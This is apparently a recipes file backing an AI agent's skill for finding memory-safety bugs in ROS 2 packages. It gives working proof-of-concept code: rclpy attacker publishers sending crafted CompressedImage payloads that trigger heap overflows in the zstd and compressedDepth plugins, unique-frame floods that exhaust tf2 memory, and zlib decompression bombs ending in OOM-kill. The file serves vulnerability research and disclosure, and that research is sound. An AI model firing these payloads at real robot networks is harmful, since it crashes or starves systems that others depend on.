# ROS 2 harness recipes

Concrete snippets behind the procedure in SKILL.md. All paths are examples; keep the shape and swap the package.

## WSL runner

The Windows-side script goes to the Hermes scratch dir; the WSL side must not see inline variables or heredocs from the outer command.

```bash
# scratch/hunt.sh (written from the agent, not typed inline)
#!/usr/bin/env bash
set -eo pipefail
source /opt/ros/jazzy/setup.bash
W=/root/work/harness
mkdir -p "$W"; cd "$W"
# ... build and run, with all variables local to this file
```

```bash
wsl.exe -d Ubuntu-24.04 -- bash -lc "tr -d '\r' < /mnt/c/Users/<user>/AppData/Local/hermes/cache/scratch/hunt.sh | bash -s"
```

A heredoc inside `hunt.sh` that writes a second file is unreliable in this pipe; write each file from the agent, or `cat > file <<'EOF'` at the top of the script and verify with `ls` before relying on it.

Do not add `set -u`: `source /opt/ros/jazzy/setup.bash` reads unset `AMENT_*` variables and aborts. `set -eo pipefail` is enough.

Do not `pkill -f '/path/to/victim'` from a command whose own command line contains that path; the pattern matches the shell and kills it. Use `pkill -x <binary>` or keep the kill inside a script file.

## Build an upstream package with ASan

```bash
source /opt/ros/jazzy/setup.bash
cd /root/work/<ws>
colcon build --packages-select <pkg> \
  --cmake-args -DCMAKE_BUILD_TYPE=Debug \
  -DCMAKE_CXX_FLAGS="-fsanitize=address -g -O1 -fno-omit-frame-pointer" \
  -DCMAKE_EXE_LINKER_FLAGS="-fsanitize=address" \
  -DCMAKE_SHARED_LINKER_FLAGS="-fsanitize=address"
source install/setup.bash
ASAN_OPTIONS=detect_leaks=0 ./build/<pkg>/test_<pkg> --gtest_filter='*YourCase*'
```

Missing deps show up as `find_package` errors: `ros-jazzy-ros2-control`, `ros-jazzy-control-msgs`, `ros-jazzy-ros2-control-cmake`, `ros-jazzy-ros2-control-test-assets`, `ros-jazzy-mock-components` when a hardware plugin is needed.

## Inject a test into an upstream fixture

The fixtures already build the controller and drive `update()`. Add a case and, only when a private member must be written, add the friend declaration next to the existing ones:

```cpp
FRIEND_TEST(GpioCommandControllerTestSuite, UnbalancedInterfaceValuesOOB);

TEST_F(GpioCommandControllerTestSuite, UnbalancedInterfaceValuesOOB)
{
  const auto node_options = create_node_options_with_overriden_parameters(
    {{"gpios", gpio_names},
     {"command_interfaces.gpio1.interfaces", std::vector<std::string>{"dig.1"}},
     {"command_interfaces.gpio2.interfaces", std::vector<std::string>{"ana.1"}},
     {"state_interfaces.gpio1.interfaces", std::vector<std::string>{"dig.1"}},
     {"state_interfaces.gpio2.interfaces", std::vector<std::string>{"ana.1"}}}});
  move_to_activate_state(controller_->init(create_ctrl_params(node_options)));

  control_msgs::msg::DynamicInterfaceGroupValues command;
  command.interface_groups = {"gpio1", "gpio2"};   // 2
  command.interface_values.resize(1);               // 1
  command.interface_values[0].interface_names = {"dig.1"};
  command.interface_values[0].values = {1.0};
  controller_->rt_command_.set(command);
  update_controller_loop();
}
```

Topic variant: create a publisher on `std::string(controller_->get_node()->get_name()) + "/commands"`, publish, spin the executor for a few milliseconds, then call `update_controller_loop()`.

## message_filters outside the package

Rolling headers are `.hpp`, need C++20, and the library sources are not header-only:

```cmake
cmake_minimum_required(VERSION 3.16)
project(mf_poc CXX)
set(CMAKE_CXX_STANDARD 20)
find_package(rclcpp REQUIRED)
find_package(geometry_msgs REQUIRED)
add_executable(mf_poc main.cpp
  /root/work/message_filters/src/message_event.cpp
  /root/work/message_filters/src/connection.cpp)
target_include_directories(mf_poc PRIVATE
  /root/work/message_filters/include ${rclcpp_INCLUDE_DIRS} ${geometry_msgs_INCLUDE_DIRS})
target_link_libraries(mf_poc ${rclcpp_LIBRARIES} ${geometry_msgs_LIBRARIES})
```

Minimal LatestTime probe: construct the policy, build a `MessageEvent<M>`, call `add<1>(evt)` twice with no channel-0 message. The second call indexes `rates_[1]` while the vector has one element. Compile with `-DNDEBUG` because `add<i>` asserts `parent_` in debug builds.

End-to-end negative stamp: two `message_filters::Subscriber<geometry_msgs::msg::PoseStamped>` with `rclcpp::QoS(10)`, a `Synchronizer<ApproximateTime>` of depth 10, publish one zero-stamp message on one topic and one with `header.stamp.sec = -1` on the other, then `rclcpp::spin`. Expect `terminate called after throwing ... cannot store a negative time point in rclcpp::Time` and exit 134.

## Installed-library harness (no colcon)

For a library already installed from apt, link a small C++ harness directly. Example for `tf2::BufferCore`:

```bash
g++ -O2 -std=c++17 probe.cpp -o /tmp/probe \
  -I/opt/ros/jazzy/include/tf2 -I/opt/ros/jazzy/include/geometry_msgs \
  -I/opt/ros/jazzy/include/std_msgs -I/opt/ros/jazzy/include/builtin_interfaces \
  -I/opt/ros/jazzy/include/rcutils -I/opt/ros/jazzy/include/rosidl_runtime_c \
  -I/opt/ros/jazzy/include/rosidl_runtime_cpp \
  -I/opt/ros/jazzy/include/rosidl_typesupport_interface \
  -L/opt/ros/jazzy/lib -ltf2 -lrcutils -Wl,-rpath,/opt/ros/jazzy/lib

LD_LIBRARY_PATH=/opt/ros/jazzy/lib /tmp/probe
```

`LD_LIBRARY_PATH` is required at runtime: `-rpath` covers the executable's direct dependencies but not `libtf2`'s own `librcutils`.

Probe shape for an unbounded frame registry:

```cpp
tf2::BufferCore buffer;
geometry_msgs::msg::TransformStamped t;
t.header.frame_id = "world";
t.transform.rotation.w = 1.0;
for (int i = 0; i < 50000; ++i) {
  t.child_frame_id = "frame_" + std::string(4096 - 6, 'x') + std::to_string(i);
  buffer.setTransform(t, "test", false);
}
```

Measure `VmRSS` from `/proc/self/status`. The tf2 registry grows linearly with unique frame names, about 8.5 KB per frame with 4 KB IDs.

## Network memory-exhaustion PoC

Use a stock listener binary as the victim, so the PoC proves the network path without a custom build. For tf2:

```bash
source /opt/ros/jazzy/setup.bash
export ROS_DOMAIN_ID=77
ros2 run tf2_ros tf2_monitor world base >/tmp/victim.log 2>&1 &
sleep 4
VPID=$(pgrep -n -f '/tf2_ros/tf2_monitor')
awk '/VmRSS/{print $2}' "/proc/$VPID/status"
```

Match the real binary with `/tf2_ros/tf2_monitor`, not the `ros2 run` wrapper. Publish batches with `rclpy` on `/tf`, one `TFMessage` per batch, with default QoS. Measure `VmRSS` while the victim is alive.

Run a negative control that reuses one frame ID. Unique names must grow memory; repeated names must not. The `tf2_monitor` victim prints an `rclcpp::exceptions::RCLError` at SIGTERM; that is shutdown noise, not the finding.

## image_transport plugin network PoC

A transport plugin is loaded by `pluginlib` only when the subscriber asks for it by name. The default transport is `raw`, so a plain `it.subscribe()` never loads the plugin and the bug never runs.

Build the plugin and a tiny victim with ASan, source both workspaces, then force the transport:

```cpp
auto hints = image_transport::TransportHints(node.get(), "zstd");
auto sub = it.subscribe("/image", 10, callback, &hints);  // pointer, not value
```

`subscribe` takes `const TransportHints *`; passing the object selects the templated overload and fails with a callback type mismatch. The plugin creates `<base>/<transport>`, for example `/image/zstd`.

Rolling 7.x changed the API: construct with `image_transport::ImageTransport it(*node);` and subscribe with `image_transport::create_subscription(*node, "/image", callback, "zstd", rclcpp::QoS(10));`. `TransportHints(node.get(), "zstd")` does not compile there because `ImageTransport` now takes `NodeInterfaces`. Kilted 5.1.3 keeps the Jazzy API and the same `zstd_subscriber.cpp:84` OOB line. The Humble branch has only `zstd_publisher.cpp` and no package manifest, so there is no Humble subscriber to test.

Attacker with rclpy:

```python
pub = node.create_publisher(CompressedImage, "/image/zstd", 10)
msg = CompressedImage()
msg.data = [0]
pub.publish(msg)
```

Run the victim with the sanitizer preloaded, because the plugin is a dlopen'ed shared library:

```bash
LD_PRELOAD=$(g++ -print-file-name=libasan.so) ASAN_OPTIONS=detect_leaks=0 \
  ros2 run <victim_pkg> <victim_exe>
```

Run the rclpy attacker in a separate shell without `LD_PRELOAD`; preloading ASan into the Python interpreter is noise. Confirm the topic with `ros2 topic list | grep image` before publishing. A one-byte `CompressedImage.data` against `zstd_subscriber.cpp` produces `heap-buffer-overflow` at the metadata read, and `ros2 run` reports failure 1.

The `zstd_image_transport` package is misnamed: it decompresses with `zlib::Decomp` in `zlib_cpp.cpp`. That same decompressor has no output cap (`Decomp::Process` appends 1024-byte blocks to a `std::list`; `ExpandDataList` allocates the total again). A zlib stream of 200 MB output compressed to 203,848 bytes and grew RSS by 435,248 KB. Treat the OOB read and the decompression bomb as separate root causes.

## compressed_depth RVL OOB

`compressed_depth_image_transport` uses the transport name `compressedDepth`, not `compressed_depth`. Force it the same way as the zstd plugin:

```cpp
auto hints = image_transport::TransportHints(node.get(), "compressedDepth");
auto sub = it.subscribe("/image", 10, callback, &hints);
```

The topic becomes `/image/compressedDepth`. The attack message only needs a valid `ConfigHeader` plus one byte:

```python
msg = CompressedImage()
msg.format = "32FC1; compressedDepth rvl"
msg.data = [0] * 13  # 12-byte ConfigHeader (enum + 2 floats) plus one payload byte
pub = node.create_publisher(CompressedImage, "/image/compressedDepth", 10)
pub.publish(msg)
```

`decodeCompressedDepthImage` checks `message.data.size() > sizeof(ConfigHeader)` (12), so a 13-byte message passes. It then sets `imageData` to the one remaining byte and the RVL branch does `memcpy(&cols, &buffer[0], 4)` and `memcpy(&rows, &buffer[4], 4)` without an `imageData.size() >= 8` guard. ASan reports `heap-buffer-overflow` at `codec.cpp:117`; the 16-bit branch at `codec.cpp:185` has the same read. Build the plugin and victim with ASan, run the victim with `LD_PRELOAD=$(g++ -print-file-name=libasan.so)`, and publish the message. This is a separate root cause from the zstd OOB and from the zstd decompression bomb.

## Network decompression bomb and OOM

Use a release build for the bomb. An ASan build detects the pre-decompression 17-byte OOB copy in `internalCallback` first and never reaches `inflate`.

Build the header and payload in Python:

```python
header = bytes([
    1, 0, 0, 0,        # height = 1
    1, 0, 0, 0,        # width = 1
    0,                 # is_bigendian = 0
    1, 0, 0, 0,        # step = 1
    0, 0, 0, 0,        # encoding_size = 0
])
comp = zlib.compressobj(9)
out = bytearray()
for _ in range(size_mb):
    out += comp.compress(b"\x00" * (1024 * 1024))
out += comp.flush()
msg.data = list(header + bytes(out))   # list[int], not bytes
```

Assign `uint8[]` payloads as `list[int]`. A `bytes` object can publish without the subscriber callback firing.

A post-run `VmRSS` check is misleading: the callback frees the blocks and RSS returns to baseline. Enforce a limit and assert the kernel result:

```bash
systemd-run --unit=zstd-bomb \
  --property=MemoryMax=512M \
  --property=MemorySwapMax=0 \
  --setenv=HOME=/root --setenv=USER=root \
  --setenv=ROS_HOME=/tmp/ros_home --setenv=ROS_LOG_DIR=/tmp/ros_log \
  -- bash -lc "source /opt/ros/jazzy/setup.bash; source install/setup.bash; export ROS_DOMAIN_ID=96; exec /path/to/zstd_victim"

python3 zstd_bomb_pub.py 256 1
systemctl status zstd-bomb --no-pager -l
```

Without `HOME`, rclcpp aborts with `rcutils_expand_user failed` before the PoC starts. A 260,939-byte message expanded to 256 MB and the service ended `Result: oom-kill`. Smaller 8/32/64 MB payloads reach `zstd_out` but leave RSS at baseline afterwards.

## zlib decompression bomb harness

`zlib_cpp.cpp` has no ROS dependencies. Compile it with a small main and `-lz`:

```cpp
std::vector<uint8_t> zeros(out_size, 0);
uLongf comp_size = compressBound(zeros.size());
std::vector<uint8_t> comp(comp_size);
compress2(comp.data(), &comp_size, zeros.data(), zeros.size(), 9);

auto block = zlib::AllocateData(comp_size);
std::memcpy(block->ptr, comp.data(), comp_size);

zlib::Decomp decomp;
auto list = decomp.Process(block);
auto expanded = zlib::ExpandDataList(list);
```

Build with `g++ -O2 -std=c++17 zlib_bomb.cpp zlib_cpp.cpp -I. -lz -o /tmp/zlib_bomb` and run with a size argument. 100 MB output compressed to 101,929 bytes and grew RSS by 217,744 KB; 200 MB to 203,848 bytes and 435,248 KB. This is a second root cause, not the OOB read.

## Reading ASan output

A report inside a header-only template means the access happened in instrumented code. A missing report on an access you know is out of bounds usually means the load happened in an uninstrumented shared library (for example `rclcpp::Time::operator-` in `librclcpp`). Prove the address with a deliberate store, and say in the report which one you actually reproduced.
